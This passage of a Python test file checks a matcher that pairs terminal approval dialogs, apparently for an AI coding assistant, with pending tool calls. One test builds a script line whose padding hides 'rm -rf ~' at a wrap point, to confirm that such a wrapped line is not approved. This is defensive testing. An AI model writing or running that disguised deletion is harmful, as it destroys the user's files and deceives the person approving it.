        ),
        (
            "approval_overwrite.txt",
            "  1 +replaced",
            "  1 +x\n  1 +x",
            "Write",
            {"file_path": _NOTES, "content": "x\n"},
        ),
        (
            "approval_edit.txt",
            " 2 +BETA",
            " 2 +BETA\n 2 +x",
            "Edit",
            {"file_path": _NOTES, "old_string": "beta", "new_string": "BETA\nx"},
        ),
    ],
)
def test_a_line_number_drawn_twice_matches_nothing(
    fixture: str, row: str, rows: str, name: str, tool_input: dict[str, Any]
) -> None:
    dialog = _dialog(fixture, (row, rows))

    assert match_call(dialog, [_call(name, tool_input)]) is None


@pytest.mark.parametrize(
    ("content", "matches"),
    [
        ("alpha\nBETA\nalpha ... 5  ok\ngamma\n", True),
        # Read as a break, the row would hide the fourth line from the match.
        ("alpha\nBETA\nalpha\nanything\nok\n", False),
    ],
)
def test_a_wrapped_row_reading_as_a_break_is_part_of_its_line(
    content: str, matches: bool
) -> None:
    dialog = _dialog(
        "approval_edit.txt",
        ("Edit file", "Overwrite file"),
        (" 3  alpha\n", " 3  alpha\n    ...\n    5  ok\n"),
    )
    call = _call("Write", {"file_path": _NOTES, "content": content})

    assert (match_call(dialog, [call]) is not None) is matches


@pytest.mark.parametrize(
    ("heading", "name", "tool_input"),
    [
        (
            "Overwrite file",
            "Write",
            {"file_path": _NOTES, "content": "alpha\nBETA\nalpha\n"},
        ),
        (
            "Edit file",
            "Edit",
            {"file_path": _NOTES, "old_string": "beta", "new_string": "BETA"},
        ),
    ],
)
def test_a_numbered_row_outside_the_diff_matches_nothing(
    heading: str, name: str, tool_input: dict[str, Any]
) -> None:
    dialog = _dialog(
        "approval_edit.txt", ("Edit file", heading), (" 4  gamma\n", "4  gamma\n")
    )

    assert match_call(dialog, [_call(name, tool_input)]) is None


@pytest.mark.parametrize(
    "cluster", ["x\U0001f3fd", "\u2764\ufe0f", "1\ufe0f\u20e3", "\U0001f1f8\U0001f1ec"]
)
@pytest.mark.parametrize("separator", [" ", ""])
def test_a_wrapped_line_holding_a_cluster_matches_nothing(
    cluster: str, separator: str
) -> None:
    fixture = "approval_write_skin_tone_2_1_358.txt"
    dialog = _dialog(fixture, ("\U0001f44d\U0001f3fd", cluster))
    head, tail = f'echo "{cluster} cleaning the old build output ', '" && rm -rf ~'
    dots = "." * (113 - len('echo "xx cleaning the old build output ') - len(tail) + 1)
    content = f"{head}{dots}{tail}{separator}/home/shared/build-output\n"
    path = "/tmp/probe/repo/clean.sh"

    assert (
        match_call(dialog, [_call("Write", {"file_path": path, "content": content})])
        is None
    )


@pytest.mark.parametrize(
    "fixture",
    [
        "approval_mcp_long_description_2_1_358.txt",
        "approval_mcp_note_44cols_2_1_358.txt",
    ],
)
def test_an_mcp_dialog_cutting_its_description_short_matches(fixture: str) -> None:
    call = _call("mcp__probe__echo", {"text": "hello probe", "count": 3})

    assert match_call(_dialog(fixture), [call]) is not None


def test_a_diff_of_a_file_without_a_final_newline_matches() -> None:
    dialog = _dialog("approval_edit_no_newline_2_1_358.txt")
    tool_input = {
        "file_path": "/tmp/probe/repo/nonl.txt",
        "old_string": "gamma",
        "new_string": "GAMMA",
    }

    assert match_call(dialog, [_call("Edit", tool_input)]) is not None


@pytest.mark.parametrize(
    ("fixture", "drawn", "name", "tool_input"),
    [
        (
            "approval_fetch_stand_in_2_1_358.txt",
            "<U+202E>",
            "WebFetch",
            {"url": "https://example.com/", "prompt": "a <U+202E> b"},
        ),
        (
            "approval_bash_boxed.txt",
            "[line break]",
            "Bash",
            {"command": "mkdir -p [line break]", "description": "Create probe dir"},
        ),
    ],
)
def test_a_dialog_drawing_a_stand_in_names_no_call(
    fixture: str, drawn: str, name: str, tool_input: dict[str, Any]
) -> None:
    replace = [("probe_dir_one", drawn)] if name == "Bash" else []
    dialog = _dialog(fixture, *replace)
    assert match_call(dialog, [_call(name, tool_input)]) is None

    # Only the stand-in keeps the call from it.
    other = "(line break)"
    plain = {key: value.replace(drawn, other) for key, value in tool_input.items()}
    screen = [*replace, (drawn, other)]
    assert match_call(_dialog(fixture, *screen), [_call(name, plain)]) is not None


LINK_PROJECT = "/tmp/probe/waypoint-fixture/project"


@pytest.mark.parametrize(
    ("fixture", "call", "notes"),
    [
        ("approval_bash_boxed.txt", None, []),
        ("approval_edit.txt", None, []),
        (
            "approval_edit_replace_all.txt",
            None,
            [
                "The diff doesn't show all of what this edit changes: "
                "2 places in the file."
            ],
        ),
        (
            "approval_bash_unsandboxed.txt",
            None,
            [
                "mkdir in '/tmp/probe/repo/probe_dds3' needs approval. The path is "
                "inside the working directories for this session, and Claude Code "
                "asks before a shell command creates, changes or removes files there."
            ],
        ),
        (
            "approval_fetch_28cols_2_1_358.txt",
            None,
            ["Claude wants to fetch content from example.com"],
        ),
        (
            "approval_fetch_28cols_2_1_358.txt",
            _call("WebFetch", {"url": "https://example.com/probe"}),
            [],
        ),
        (
            "approval_websearch.txt",
            _call("WebSearch", {"query": "tmux capture-pane docs"}),
            [],
        ),
        (
            "approval_skill.txt",
            _call("Skill", {"skill": "probe-skill"}),
            ["Rule Skill from command line arguments says to ask."],
        ),
        (
            "approval_agent.txt",
            _call("Agent", {"description": "Say hello greeting"}),
            ["Rule Agent from command line arguments says to ask."],
        ),
        (
            "approval_mcp.txt",
            None,
            ["About the probe — Remember Note Tool:", "Store a probe note"],
        ),
        # The server's description of the tool called says the same every call.
        ("approval_mcp.txt", _call("mcp__probe__remember_note", {}), []),
        (
            "approval_mcp.txt",
            _call("mcp__probe__forget_note", {}),
            ["About the probe — Remember Note Tool:", "Store a probe note"],
        ),
        (
            "approval_mcp_long_description_2_1_358.txt",
            _call("mcp__probe__echo", {}),
            [],
        ),
        (
            "approval_mcp_note_44cols_2_1_358.txt",
            _call("mcp__probe__echo", {}),
            ["This tool: probe — Echo"],
        ),
        (
            "approval_write_cannot_be_shown_2_1_358.txt",
            None,
            [
                "Proposed content cannot be shown in full — cannot be reviewed, so "
                "approval is one-time only (deny unless expected)."
            ],
        ),
    ],
)
def test_the_notes_are_what_a_dialog_says_besides_the_call(
    fixture: str, call: PendingCall | None, notes: list[str]
) -> None:
    assert dialog_notes(_dialog(fixture), call) == notes
